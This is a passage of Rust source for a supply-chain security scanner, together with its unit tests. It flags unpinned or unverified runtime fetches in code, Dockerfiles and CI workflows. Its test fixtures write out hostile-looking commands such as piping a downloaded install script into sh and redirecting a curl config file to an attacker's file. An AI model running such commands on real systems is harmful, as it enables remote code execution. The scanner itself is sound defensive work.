                        source_file,
                        line_num,
                        action_name,
                        collector,
                        config,
                        before,
                    );
                }
                if collector.findings.len() > before
                    && let Some(finding) = collector.findings.last_mut()
                {
                    finding.pattern_matched = line.trim().to_string();
                    finding.description = format!(
                        "{language} runtime fetch uses a statically concatenated external URL without version pinning"
                    );
                }
            }
            continue;
        }
        if let Some(literal) = static_sink_literal(argument) {
            if !audit_patterns::is_http_url(literal)
                && let Some(decoded) = decode_javascript_url_literal(literal)
                && audit_patterns::is_http_url(&decoded)
            {
                let synthetic = if language == "Python" {
                    format!("requests.get(\"{decoded}\")")
                } else {
                    format!("fetch(\"{decoded}\")")
                };
                let before = collector.findings.len();
                match language {
                    "JavaScript" => check_patterns(
                        &JS_PATTERNS,
                        &synthetic,
                        source_file,
                        line_num,
                        action_name,
                        collector,
                    ),
                    "Python" => check_patterns(
                        &PY_PATTERNS,
                        &synthetic,
                        source_file,
                        line_num,
                        action_name,
                        collector,
                    ),
                    _ => {}
                }
                if collector.findings.len() == before {
                    check_url_patterns(
                        patterns,
                        &synthetic,
                        source_file,
                        line_num,
                        action_name,
                        collector,
                        config,
                        before,
                    );
                }
                if collector.findings.len() > before
                    && let Some(finding) = collector.findings.last_mut()
                {
                    finding.pattern_matched = line.trim().to_string();
                    finding.description = format!(
                        "{language} runtime fetch uses an escaped external URL without version pinning"
                    );
                }
            }
            continue;
        }
        if argument.starts_with(['\'', '"', '`'])
            && (patterns
                .iter()
                .any(|pattern| pattern.regex.is_match(&line[sink_index..]))
                || match language {
                    "JavaScript" => JS_PATTERNS
                        .iter()
                        .any(|pattern| pattern.regex.is_match(&line[sink_index..])),
                    "Python" => PY_PATTERNS
                        .iter()
                        .any(|pattern| pattern.regex.is_match(&line[sink_index..])),
                    _ => false,
                })
        {
            continue;
        }
        let name: String = argument
            .chars()
            .take_while(|c| *c == '_' || *c == '$' || c.is_ascii_alphanumeric())
            .collect();
        if name.is_empty() {
            if !report_unresolved {
                continue;
            }
            collector.push_finding(AuditFinding::new(
                &audit_patterns::Severity::Medium,
                &category,
                action_name,
                source_file,
                line_num,
                line,
                format!(
                    "{language} runtime fetch URL is non-literal and could not be verified statically"
                ),
            ));
            continue;
        }
        if let Some(url) = bindings.get(&name) {
            let synthetic = if language == "Python" {
                format!("requests.get(\"{url}\")")
            } else {
                format!("fetch(\"{url}\")")
            };
            let before = collector.findings.len();
            match language {
                "JavaScript" => check_patterns(
                    &JS_PATTERNS,
                    &synthetic,
                    source_file,
                    line_num,
                    action_name,
                    collector,
                ),
                "Python" => check_patterns(
                    &PY_PATTERNS,
                    &synthetic,
                    source_file,
                    line_num,
                    action_name,
                    collector,
                ),
                _ => {}
            }
            if collector.findings.len() == before {
                check_url_patterns(
                    patterns,
                    &synthetic,
                    source_file,
                    line_num,
                    action_name,
                    collector,
                    config,
                    before,
                );
            }
            if collector.findings.len() > before
                && let Some(finding) = collector.findings.last_mut()
            {
                finding.pattern_matched = line.trim().to_string();
                finding.description = format!(
                    "{} runtime fetch uses `{name}`, bound to an external URL without version pinning",
                    language
                );
            }
        } else {
            if !report_unresolved {
                continue;
            }
            collector.push_finding(AuditFinding::new(
                &audit_patterns::Severity::Medium,
                &category,
                action_name,
                source_file,
                line_num,
                line,
                format!(
                    "{language} runtime fetch URL is non-literal and could not be verified statically"
                ),
            ));
        }
    }
}

fn sink_argument_start(
    line: &str,
    marker: &str,
    index: usize,
    quotes: &JavaScriptQuoteIndex,
) -> Option<usize> {
    let boundary = line[..index].chars().next_back();
    let prefix = line[..index].trim_end();
    let valid_boundary = boundary.is_none_or(|c| {
        c == '.' && marker == "fetch"
            || c != '.' && c != '_' && c != '$' && !c.is_ascii_alphanumeric()
    });
    if !valid_boundary || quotes.is_quoted(index) || prefix.ends_with("function") {
        return None;
    }

    let mut offset = index + marker.len();
    loop {
        let remaining = &line[offset..];
        let trimmed = remaining.trim_start();
        offset += remaining.len() - trimmed.len();
        if let Some(comment) = line[offset..].strip_prefix("/*") {
            let end = comment.find("*/")?;
            offset += 2 + end + 2;
            continue;
        }
        return line[offset..].starts_with('(').then_some(offset + 1);
    }
}

// Scans only as far as the furthest position asked about. Dependency passes
// ask about loader calls near the top of most files, and scanning whole files
// on every pass made many-file actions slower than per-query prefix scans.
pub(crate) struct JavaScriptQuoteIndex<'a> {
    line: &'a str,
    scan: std::cell::RefCell<JavaScriptQuoteScan>,
}

#[derive(Default)]
struct JavaScriptQuoteScan {
    next: usize,
    quoted: Vec<bool>,
    quote: Option<char>,
    escaped: bool,
    template_expressions: Vec<usize>,
}

impl<'a> JavaScriptQuoteIndex<'a> {
    pub(crate) fn new(line: &'a str) -> Self {
        Self {
            line,
            scan: std::cell::RefCell::new(JavaScriptQuoteScan {
                quoted: vec![false],
                ..JavaScriptQuoteScan::default()
            }),
        }
    }

    pub(crate) fn is_quoted(&self, position: usize) -> bool {
        let mut scan = self.scan.borrow_mut();
        while scan.next < position {
            scan.step(self.line);
        }
        scan.quoted.get(position).copied().unwrap_or(false)
    }
}

impl JavaScriptQuoteScan {
    fn step(&mut self, line: &str) {
        let mut characters = line[self.next..].chars();
        let character = characters.next().expect("callers query within the line");
        let mut end = self.next + character.len_utf8();
        if self.escaped {
            self.escaped = false;
        } else if character == '\\' && self.quote.is_some() {
            self.escaped = true;
        } else if self.quote == Some('`') && character == '$' && characters.next() == Some('{') {
            // A prefix ending at `$` has not entered the expression yet.
            self.mark(end, true);
            end += 1;
            self.quote = None;
            self.template_expressions.push(1);
        } else if matches!(character, '\'' | '"' | '`') {
            self.quote = if self.quote == Some(character) {
                None
            } else if self.quote.is_none() {
                Some(character)
            } else {
                self.quote
            };
        } else if self.quote.is_none()
            && let Some(depth) = self.template_expressions.last_mut()
        {
            if character == '{' {
                *depth += 1;
            } else if character == '}' {
                *depth -= 1;
                if *depth == 0 {
                    self.template_expressions.pop();
                    self.quote = Some('`');
                }
            }
        }
        self.mark(end, self.quote.is_some());
        self.next = end;
    }

    fn mark(&mut self, position: usize, quoted: bool) {
        if self.quoted.len() <= position {
            self.quoted.resize(position + 1, false);
        }
        self.quoted[position] = quoted;
    }
}

#[cfg(test)]
fn javascript_position_is_quoted(line: &str, position: usize) -> bool {
    let mut quote = None;
    let mut escaped = false;
    let mut template_expressions: Vec<usize> = Vec::new();
    let mut characters = line[..position].chars().peekable();
    while let Some(character) = characters.next() {
        if escaped {
            escaped = false;
        } else if character == '\\' && quote.is_some() {
            escaped = true;
        } else if quote == Some('`') && character == '$' && characters.peek() == Some(&'{') {
            characters.next();
            quote = None;
            template_expressions.push(1);
        } else if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else if quote.is_none() {
                Some(character)
            } else {
                quote
            };
        } else if quote.is_none()
            && let Some(depth) = template_expressions.last_mut()
        {
            if character == '{' {
                *depth += 1;
            } else if character == '}' {
                *depth -= 1;
                if *depth == 0 {
                    template_expressions.pop();
                    quote = Some('`');
                }
            }
        }
    }
    quote.is_some()
}

fn static_sink_literal(argument: &str) -> Option<&str> {
    let quote = argument
        .chars()
        .next()
        .filter(|c| matches!(c, '\'' | '"' | '`'))?;
    let body = &argument[quote.len_utf8()..];
    let end = closing_quote(body, quote)?;
    if quote == '`' && body[..end].contains("${") {
        return None;
    }
    let trailing = body[end + quote.len_utf8()..].trim_start();
    (trailing.starts_with(')') || trailing.starts_with(',')).then_some(&body[..end])
}

fn static_concatenated_sink_url(argument: &str) -> Option<String> {
    let mut remaining = argument.trim_start();
    let mut joined = String::new();
    let mut literals = 0usize;
    loop {
        let quote = remaining
            .chars()
            .next()
            .filter(|character| matches!(character, '\'' | '"' | '`'))?;
        let body = &remaining[quote.len_utf8()..];
        let end = closing_quote(body, quote)?;
        let literal = &body[..end];
        if quote == '`' && literal.contains("${") {
            return None;
        }
        joined.push_str(&decode_javascript_url_literal(literal)?);
        literals += 1;
        remaining = body[end + quote.len_utf8()..].trim_start();

        if let Some(next) = remaining.strip_prefix('+') {
            remaining = next.trim_start();
            continue;
        }
        if remaining.starts_with(['\'', '"', '`']) {
            continue;
        }
        return (literals > 1 && (remaining.starts_with(')') || remaining.starts_with(',')))
            .then_some(joined);
    }
}

pub(crate) fn scan_dockerfile_content(
    content: &str,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
) {
    // Dockerfile RUN instructions lean heavily on trailing-backslash
    // continuations; scan logical lines so a fetch split across physical
    // lines is still seen whole.
    let logical = join_docker_continuations(content);

    // Multi-stage builds name stages via `FROM … AS <name>`. Collect those
    // names so a later `FROM <name>` is recognized as a stage reference, not an
    // image pull — otherwise it false-positives as an untagged image.
    let stage_names: HashSet<String> = logical
        .iter()
        .filter_map(|(_, line)| audit_patterns::dockerfile_stage_alias(line))
        .collect();

    // Escalate `RUN curl ... | sh` from medium (DOCKER_RUN_CURL) to high.
    let mut pipe_shell_lines: HashSet<usize> = HashSet::new();
    for (li, (start, _)) in logical.iter().enumerate() {
        let line_num = start + 1;
        let before = collector.findings.len();
        check_pipe_patterns(&logical, li, source_file, line_num, action_name, collector);
        if collector.findings.len() > before {
            pipe_shell_lines.insert(line_num);
        }
    }

    for (li, (start, line)) in logical.iter().enumerate() {
        let line = line.as_str();
        let line_num = start + 1;

        if audit_patterns::DOCKER_FROM_DIGEST.is_match(line) {
            continue;
        }
        if pipe_shell_lines.contains(&line_num) {
            continue;
        }
        // `FROM <stage>` (an earlier build stage) and `FROM scratch` (the empty
        // base) are not unpinned image pulls — there's nothing to pin.
        if let Some(base) = audit_patterns::dockerfile_from_base(line)
            && (base == "scratch" || stage_names.contains(&base))
        {
            continue;
        }

        let before = collector.findings.len();
        check_patterns(
            &DOCKER_PATTERNS,
            line,
            source_file,
            line_num,
            action_name,
            collector,
        );

        check_url_patterns(
            &DOCKER_URL_PATTERNS,
            line,
            source_file,
            line_num,
            action_name,
            collector,
            config,
            before,
        );

        if has_unpinned_git_clone(line) {
            if git_clone_has_bound_sha_checkout(&logical, li) {
                collector.push_allowed(AuditMatch::new(
                    &audit_patterns::Severity::Medium,
                    &audit_patterns::Category::DockerUnpinned,
                    action_name,
                    source_file,
                    line_num,
                    line,
                    "followed by SHA checkout",
                ));
            } else {
                collector.push_finding(AuditFinding::new(
                    &audit_patterns::Severity::Medium,
                    &audit_patterns::Category::DockerUnpinned,
                    action_name,
                    source_file,
                    line_num,
                    line,
                    "git clone in Dockerfile without pinned ref",
                ));
            }
        }
    }
    scan_docker_run_documents(content, source_file, action_name, collector);
}

/// Fetches in the scripts `RUN` instructions hold in here-documents, reported
/// as they are on a `RUN` line of their own.
fn scan_docker_run_documents(
    content: &str,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
) {
    for (_, documents) in docker_run_documents(content) {
        for (first, text) in documents {
            for (start, line) in join_continuations(&text) {
                let line_num = first + start + 1;
                let reported = collector.findings.iter().any(|finding| {
                    finding.source_file == source_file && finding.line == Some(line_num)
                });
                if reported || is_shell_comment_line(&line) {
                    continue;
                }
                let instruction = format!("RUN {}", line.trim_start());
                for pattern in DOCKER_PATTERNS
                    .iter()
                    .filter(|pattern| pattern.regex.is_match(&instruction))
                {
                    collector.push_finding(AuditFinding::from_pattern(
                        pattern,
                        action_name,
                        source_file,
                        line_num,
                        &line,
                    ));
                }
            }
        }
    }
}

enum NonLiteralFetch {
    None,
    Finding,
    ExtraDataFormat,
}

fn classify_non_literal_executable(line: &str, config: &Config) -> NonLiteralFetch {
    let mut extra_data_format = false;
    for target in non_literal_fetch_targets(line) {
        if target.contains('$') || target == "/dev/null" {
            continue;
        }
        if config.is_extra_data_format_exempt(&target) {
            extra_data_format = true;
        } else if !config.is_data_format_exempt(&target) {
            return NonLiteralFetch::Finding;
        }
    }
    if extra_data_format {
        NonLiteralFetch::ExtraDataFormat
    } else {
        NonLiteralFetch::None
    }
}

fn push_pkg_finding(
    rule: &PkgRule,
    line: &str,
    source_file: &str,
    line_num: usize,
    action_name: &str,
    collector: &mut AuditCollector,
) {
    collector.push_finding(AuditFinding::new(
        &rule.severity,
        &audit_patterns::Category::ShellFetch,
        action_name,
        source_file,
        line_num,
        line,
        rule.description,
    ));
}

#[allow(clippy::too_many_arguments)]
fn check_url_patterns(
    patterns: &[Pattern],
    line: &str,
    source_file: &str,
    line_num: usize,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
    since: usize,
) {
    // The URL classification below is line-level, so every matching pattern
    // would reach the identical verdict on the identical URL set: record once
    // for the first match instead of once per pattern (`curl … && wget …`
    // previously emitted two findings for the same line).
    let shell = patterns
        .first()
        .is_some_and(|pattern| matches!(pattern.category, audit_patterns::Category::ShellFetch));
    let bare_urls = if shell {
        crate::audit_shell::schemeless_fetch_urls(line)
    } else {
        Vec::new()
    };
    let Some(pattern) = patterns
        .iter()
        .find(|p| p.regex.is_match(line))
        .or_else(|| (!bare_urls.is_empty()).then(|| &patterns[0]))
    else {
        return;
    };

    let written_urls: Vec<&str> = if shell {
        shell_urls(line).into_iter().map(|(_, url)| url).collect()
    } else {
        extract_urls(line).collect()
    };
    let urls: Vec<_> = written_urls
        .into_iter()
        .map(|url| (url.to_string(), url.to_string()))
        .chain(
            bare_urls
                .into_iter()
                .map(|url| (format!("https://{url}"), url)),
        )
        .collect();
    if urls
        .iter()
        .any(|(url, _)| audit_patterns::url_is_latest(url))
    {
        let finding = AuditFinding::new(
            &audit_patterns::Severity::High,
            &pattern.category,
            action_name,
            source_file,
            line_num,
            line,
            "runtime fetch from a 'latest' URL — can change without notice",
        );
        // A language rule checked against this same text may already report
        // this fetch; one fetch must not be charged twice by audit or score.
        // Separate invocations can share a line number (inline run blocks all
        // start at 1), so only findings from this invocation count.
        if !collector.findings[since..].iter().any(|existing| {
            existing.source_file == finding.source_file
                && existing.line == finding.line
                && existing.category == finding.category
                && existing.severity == finding.severity
        }) {
            collector.push_finding(finding);
        }
        return;
    }

    // Check EVERY URL, not just the first: a versioned/trusted decoy before
    // the real fetch must not suppress the finding. Allowed only if all URLs
    // are exempt; any unexempt one is a finding.
    let shell_url_ambiguous = matches!(pattern.category, audit_patterns::Category::ShellFetch)
        && (audit_patterns::SH_CURL_UNVERSIONED.is_match(line)
            || audit_patterns::SH_WGET_UNVERSIONED.is_match(line)
            || audit_patterns::SH_DENO_URL.is_match(line))
        && !shell_urls_are_literal(line);
    let mut allowed_reasons = Vec::new();
    let mut dangerous = false;
    for (url, operand) in &urls {
        if url.contains('\\') {
            dangerous = true;
            continue;
        }
        let reason = if shell_url_ambiguous
            || url != operand && operand.contains(['$', '`', '\\', '*', '?', '[', ']'])
        {
            // jq classifies the response as data independently of URL components.
            if url_piped_to_jq(line, operand) {
                "piped to jq"
            } else {
                dangerous = true;
                continue;
            }
        } else if url_has_version(url) {
            "versioned URL"
        } else if config.is_host_trusted(url) {
            REASON_TRUSTED_HOST
        } else if config.is_extra_data_format_exempt(url) {
            REASON_EXTRA_DATA_FORMAT
        } else if config.is_data_format_exempt(url) {
            "data format URL"
        } else if url_piped_to_jq(line, operand) {
            "piped to jq"
        } else {
            dangerous = true;
            continue;
        };
        if !allowed_reasons.contains(&reason) {
            allowed_reasons.push(reason);
        }
    }

    for reason in allowed_reasons {
        collector.push_allowed(AuditMatch::from_pattern(
            pattern,
            action_name,
            source_file,
            line_num,
            line,
            reason,
        ));
    }
    if dangerous {
        collector.push_finding(AuditFinding::from_pattern(
            pattern,
            action_name,
            source_file,
            line_num,
            line,
        ));
    }
    // No URL on the line: nothing to record.
}

/// Lines a quoted program may take in before its end is given up on.
const MAX_QUOTED_LINES: usize = 200;

/// Whether an interpreter runs what a fetch on logical line `li` prints. A
/// program quoted across several lines is read whole before it is judged.
fn line_pipes_fetch_to_interpreter(logical: &[(usize, String)], li: usize) -> bool {
    let line = run_instruction_command(&logical[li].1);
    if !fetch_piped_to_interpreter(line) {
        return false;
    }
    if shell_quotes_close(line) {
        return true;
    }
    let mut command = line.to_string();
    for (_, next) in logical.iter().skip(li + 1).take(MAX_QUOTED_LINES) {
        command.push('\n');
        command.push_str(next);
        if shell_quotes_close(&command) {
            return fetch_piped_to_interpreter(&command);
        }
    }
    true
}

/// A Dockerfile `RUN` instruction's command, or any other line as it is.
fn run_instruction_command(line: &str) -> &str {
    line.trim_start()
        .split_once(char::is_whitespace)
        .filter(|(instruction, _)| instruction.eq_ignore_ascii_case("RUN"))
        .map_or(line, |(_, command)| command)
}

fn check_pipe_patterns(
    logical: &[(usize, String)],
    li: usize,
    source_file: &str,
    line_num: usize,
    action_name: &str,
    collector: &mut AuditCollector,
) {
    let line = logical[li].1.as_str();
    let (piped, substituted) = SHELL_PIPE_PATTERNS
        .split_first()
        .expect("the pipe rule comes first");
    let pattern = if line_pipes_fetch_to_interpreter(logical, li) {
        Some(piped)
    } else {
        substituted
            .iter()
            .find(|pattern| pattern.regex.is_match(line))
    };
    if let Some(pattern) = pattern {
        collector.push_finding(AuditFinding::from_pattern(
            pattern,
            action_name,
            source_file,
            line_num,
            line,
        ));
    }
}

fn check_patterns(
    patterns: &[Pattern],
    line: &str,
    source_file: &str,
    line_num: usize,
    action_name: &str,
    collector: &mut AuditCollector,
) {
    for pattern in patterns {
        if pattern.regex.is_match(line) {
            collector.push_finding(AuditFinding::from_pattern(
                pattern,
                action_name,
                source_file,
                line_num,
                line,
            ));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::LazyLock;

    static DEFAULT_CONFIG: LazyLock<Config> = LazyLock::new(Config::default);

    #[test]
    fn collector_drops_allowed_when_not_verbose() {
        let mut c = AuditCollector::new(false);
        c.push_allowed(AuditMatch::new(
            &audit_patterns::Severity::Medium,
            &audit_patterns::Category::ShellFetch,
            "",
            "test",
            1,
            "curl https://example.com/v1.2.3/foo",
            "versioned URL",
        ));
        assert!(c.allowed.is_empty());
    }

    #[test]
    fn collector_keeps_allowed_when_verbose() {
        let mut c = AuditCollector::new(true);
        c.push_allowed(AuditMatch::new(
            &audit_patterns::Severity::Medium,
            &audit_patterns::Category::ShellFetch,
            "",
            "test",
            1,
            "curl https://example.com/v1.2.3/foo",
            "versioned URL",
        ));
        assert_eq!(c.allowed.len(), 1);
    }

    #[test]
    fn find_run_line_advances_past_earlier_match() {
        // Two `run:` blocks both start with `echo hello`. The second one must
        // map to its own line, not the first occurrence, so checksum-suppression
        // windows and SARIF locations stay anchored correctly.
        let yaml = "\
jobs:
  a:
    steps:
      - run: |
          echo hello
          curl https://example.com/install.sh | sh
      - run: |
          echo hello
          curl https://example.com/install.sh | sh
";
        let (first, cursor) = find_run_line(yaml, "echo hello\n          curl ...", 0);
        assert_eq!(first, 5, "first block should anchor at line 5");
        let (second, _) = find_run_line(yaml, "echo hello\n          curl ...", cursor);
        assert_eq!(
            second, 8,
            "second block must skip the first block's first-line match"
        );
    }

    #[test]
    fn find_run_line_advances_past_the_previous_block_body() {
        let yaml = "\
jobs:
  a:
    steps:
      - run: |
          echo first
          echo shared
      - run: |
          echo shared
          echo second
";
        let (first, cursor) = find_run_line(yaml, "echo first\necho shared", 0);
        assert_eq!(first, 5);
        let (second, _) = find_run_line(yaml, "echo shared\necho second", cursor);
        assert_eq!(second, 8);
    }

    #[test]
    fn find_run_line_empty_run_content() {
        let (line, cursor) = find_run_line("foo\nbar\n", "", 0);
        assert_eq!((line, cursor), (0, 0));
    }

    #[test]
    fn find_run_line_no_match_preserves_cursor() {
        let (line, cursor) = find_run_line("foo\nbar\n", "baz", 1);
        assert_eq!((line, cursor), (0, 1));
    }

    #[test]
    fn find_run_line_prefers_exact_trimmed_match() {
        // A longer line that `contains` the target shouldn't steal the
        // anchor from the actual run block's first line further down.
        let file = "\
prefix echo hello world
    echo hello
more stuff
";
        let (line, cursor) = find_run_line(file, "echo hello", 0);
        assert_eq!((line, cursor), (2, 2));
    }

    #[test]
    fn find_run_line_falls_back_to_contains() {
        // No exact trimmed match exists, so `contains` still anchors.
        let file = "echo hello world\nother\n";
        let (line, cursor) = find_run_line(file, "echo hello", 0);
        assert_eq!((line, cursor), (1, 1));
    }

    #[test]
    fn extract_run_blocks_recurses_into_parallel_steps() {
        let yaml = r#"
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: echo outside
      - parallel:
          - run: echo nested one
          - name: Nested two
            run: |
              echo nested two
"#;
        let blocks = extract_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let runs = blocks.iter().map(|(_, run)| run.trim()).collect::<Vec<_>>();

        assert_eq!(
            runs,
            vec!["echo outside", "echo nested one", "echo nested two"]
        );
    }

    #[test]
    fn extract_run_blocks_anchors_nested_parallel_blocks_in_document_order() {
        let yaml = "\
jobs:
  test:
    steps:
      - run: |
          echo shared
          echo first
      - parallel:
          - run: |
              echo shared
              echo nested
      - run: |
          echo shared
          echo third
";
        let blocks = extract_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let lines = blocks.iter().map(|(line, _run)| *line).collect::<Vec<_>>();

        assert_eq!(lines, vec![5, 9, 12]);
    }

    #[test]
    fn extract_job_run_blocks_preserves_working_directory_precedence() {
        let yaml = r#"
defaults:
  run:
    working-directory: workflow
jobs:
  first:
    defaults:
      run:
        working-directory: job
    steps:
      - run: echo job
      - working-directory: step
        run: echo step
  second:
    steps:
      - run: echo workflow
"#;
        let jobs = extract_job_run_blocks(Path::new("workflow.yml"), yaml).unwrap();

        assert_eq!(jobs.len(), 2);
        assert_eq!(jobs[0][0].working_directory.as_deref(), Some("job"));
        assert_eq!(jobs[0][1].working_directory.as_deref(), Some("step"));
        assert_eq!(jobs[1][0].working_directory.as_deref(), Some("workflow"));
    }

    #[test]
    fn shell_state_crosses_steps_within_a_job_but_not_job_boundaries() {
        let yaml = r#"
jobs:
  first:
    steps:
      - run: curl -o tool.sig https://example.com/v1.2.3/tool.sig
      - run: |
          curl -o tool https://example.com/tool
          gpg --verify tool.sig tool
  second:
    steps:
      - run: curl -o other.sig https://example.com/v1.2.3/other.sig
  third:
    steps:
      - run: |
          curl -o other https://example.com/other
          gpg --verify other.sig other
"#;
        let jobs = extract_job_run_blocks(Path::new("workflow.yml"), yaml).unwrap();
        let mut c = AuditCollector::new(false);

        for blocks in jobs {
            let mut state = ShellScanState::default();
            for block in blocks {
                scan_shell_content_with_state(
                    &block.content,
                    "workflow.yml",
                    block.line,
                    "",
                    &mut c,
                    &DEFAULT_CONFIG,
                    &mut state,
                );
            }
        }

        assert_eq!(c.findings.len(), 1);
        assert_eq!(
            c.findings[0].pattern_matched,
            "curl -o tool https://example.com/tool"
        );
    }

    #[test]
    fn shell_state_carries_config_and_runtime_key_taint_between_steps() {
        for (first_step, second_step) in [
            (
                "ln -sf attacker.rc ~/.curlrc",
                "curl https://example.com/v1.2.3/tool.sig\ncurl -q -o tool https://example.com/tool\ngpg --verify tool.sig tool",
            ),
            (
                "curl -o key.asc https://example.com/v1.2.3/key.asc\ngpg --import key.asc",
                "curl -q -o tool https://example.com/tool\ngpg --verify committed.sig tool",
            ),
        ] {
            let mut c = AuditCollector::new(false);
            let mut state = ShellScanState::default();
            scan_shell_content_with_state(
                first_step,
                "workflow.yml",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );
            scan_shell_content_with_state(
                second_step,
                "workflow.yml",
                2,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );

            assert_eq!(c.findings.len(), 1, "first step: {first_step}");
        }
    }

    #[test]
    fn shell_state_preserves_inline_digest_and_completed_verification() {
        let digest = "a".repeat(64);
        let mut c = AuditCollector::new(false);
        let mut state = ShellScanState::default();
        scan_shell_content_with_state(
            "curl -o key.asc https://example.com/v1.2.3/key.asc\ngpg --import key.asc",
            "workflow.yml",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        scan_shell_content_with_state(
            &format!(
                "curl -o tool https://example.com/tool\necho '{digest}  tool' | shasum -a 256 -c -"
            ),
            "workflow.yml",
            3,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        scan_shell_content_with_state(
            "curl -K runtime.conf https://example.com/v1.2.3/later",
            "workflow.yml",
            5,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );

        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_state_does_not_carry_step_local_wget_environment() {
        let mut c = AuditCollector::new(false);
        let mut state = ShellScanState::default();
        scan_shell_content_with_state(
            "export WGETRC=./runtime.wgetrc",
            "workflow.yml",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        scan_shell_content_with_state(
            "wget -O tool https://example.com/tool\ngpg --verify committed.sig tool",
            "workflow.yml",
            2,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );

        assert!(c.findings.is_empty());
    }

    #[test]
    fn shell_state_orders_same_line_artifact_transfers() {
        for (setup, expected_findings) in [
            (
                "mv committed.sig trusted.sig && curl -o committed.sig https://example.com/v1.2.3/committed.sig",
                0,
            ),
            (
                "curl -o downloaded.sig https://example.com/v1.2.3/downloaded.sig && mv downloaded.sig trusted.sig",
                1,
            ),
        ] {
            let mut c = AuditCollector::new(false);
            let mut state = ShellScanState::default();
            scan_shell_content_with_state(
                setup,
                "workflow.yml",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );
            scan_shell_content_with_state(
                "curl -o tool https://example.com/tool\ngpg --verify trusted.sig tool",
                "workflow.yml",
                2,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );

            assert_eq!(c.findings.len(), expected_findings, "setup: {setup}");
        }
    }

    #[test]
    fn shell_state_tracks_or_taints_inline_directory_changes() {
        for setup in [
            "mkdir -p dl && cd dl && curl -o tool.sig https://example.com/v1.2.3/tool.sig",
            "mkdir -p dl\ncd dl\ncurl -o tool.sig https://example.com/v1.2.3/tool.sig",
            "mkdir -p dl && (cd dl && curl -o tool.sig https://example.com/v1.2.3/tool.sig)",
            "mkdir -p dl\npushd dl\ncurl -o tool.sig https://example.com/v1.2.3/tool.sig\npopd",
            "cd \"$RUNTIME_DIR\" && curl -o tool.sig https://example.com/v1.2.3/tool.sig",
        ] {
            let mut c = AuditCollector::new(false);
            let mut state = ShellScanState::default();
            scan_shell_content_with_state(
                setup,
                "workflow.yml",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );
            scan_shell_content_with_state(
                "curl -o tool https://example.com/tool\ngpg --verify dl/tool.sig tool",
                "workflow.yml",
                2,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );

            assert_eq!(c.findings.len(), 1, "setup: {setup}");
        }
    }

    #[test]
    fn shell_directory_state_binds_the_payload_and_resets_between_steps() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "mkdir -p dl\ncd dl\ncurl -o tool https://example.com/tool\ngpg --verify ../trusted.sig tool",
            "workflow.yml",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert!(c.findings.is_empty());

        scan_shell_content(
            "curl -o tool https://example.com/tool\ncd dl\ngpg --verify ../trusted.sig tool",
            "workflow.yml",
            5,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);

        let mut state = ShellScanState::default();
        scan_shell_content_with_state(
            "cd dl",
            "workflow.yml",
            8,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        scan_shell_content_with_state(
            "curl -o reset https://example.com/reset\ngpg --verify trusted.sig reset",
            "workflow.yml",
            9,
            "",
            &mut c,
            &DEFAULT_CONFIG,
            &mut state,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn shell_directory_state_is_ordered_within_a_logical_line() {
        let mut c = AuditCollector::new(false);
        scan_shell_content(
            "curl -o wrong https://example.com/wrong && cd dl && gpg --verify ../trusted.sig wrong",
            "workflow.yml",
            1,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);

        scan_shell_content(
            "cd dl && curl -o right https://example.com/right && gpg --verify ../trusted.sig right",
            "workflow.yml",
            2,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);

        scan_shell_content(
            "curl -o completed https://example.com/completed && gpg --verify trusted.sig completed && cd dl",
            "workflow.yml",
            3,
            "",
            &mut c,
            &DEFAULT_CONFIG,
        );
        assert_eq!(c.findings.len(), 1);
    }

    #[test]
    fn shell_path_binding_review_variants_fail_closed() {
        for (setup, signature) in [
            (
                "mkdir -p dl\nif cd dl; then curl -o tool.sig https://example.com/v1.2.3/tool.sig; fi\ncd ..",
                "dl/tool.sig",
            ),
            (
                "mkdir -p dl\nSet-Location dl\ncurl -o tool.sig https://example.com/v1.2.3/tool.sig\nSet-Location ..",
                "dl/tool.sig",
            ),
            (
                "mkdir -p dl\ncurl -o dl/tool.sig https://example.com/v1.2.3/tool.sig\nln -s dl alias",
                "alias/tool.sig",
            ),
        ] {
            let mut c = AuditCollector::new(false);
            let mut state = ShellScanState::default();
            scan_shell_content_with_state(
                setup,
                "workflow.yml",
                1,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );
            scan_shell_content_with_state(
                &format!("curl -o tool https://example.com/tool\ngpg --verify {signature} tool"),
                "workflow.yml",
                5,
                "",
                &mut c,
                &DEFAULT_CONFIG,
                &mut state,
            );

            assert_eq!(c.findings.len(), 1, "setup: {setup}");
        }

        for verification in [
            "gpg --verify <(curl https://example.com/v1.2.3/tool.sig) tool",
            "gpg --verify /dev/stdin tool <tool.sig",
            "! gpg --verify trusted.sig tool",
            "sha256sum -c tool",
        ] {
            let mut c = AuditCollector::new(false);
            scan_shell_content(
                &format!("curl -o tool https://example.com/tool\n{verification}"),
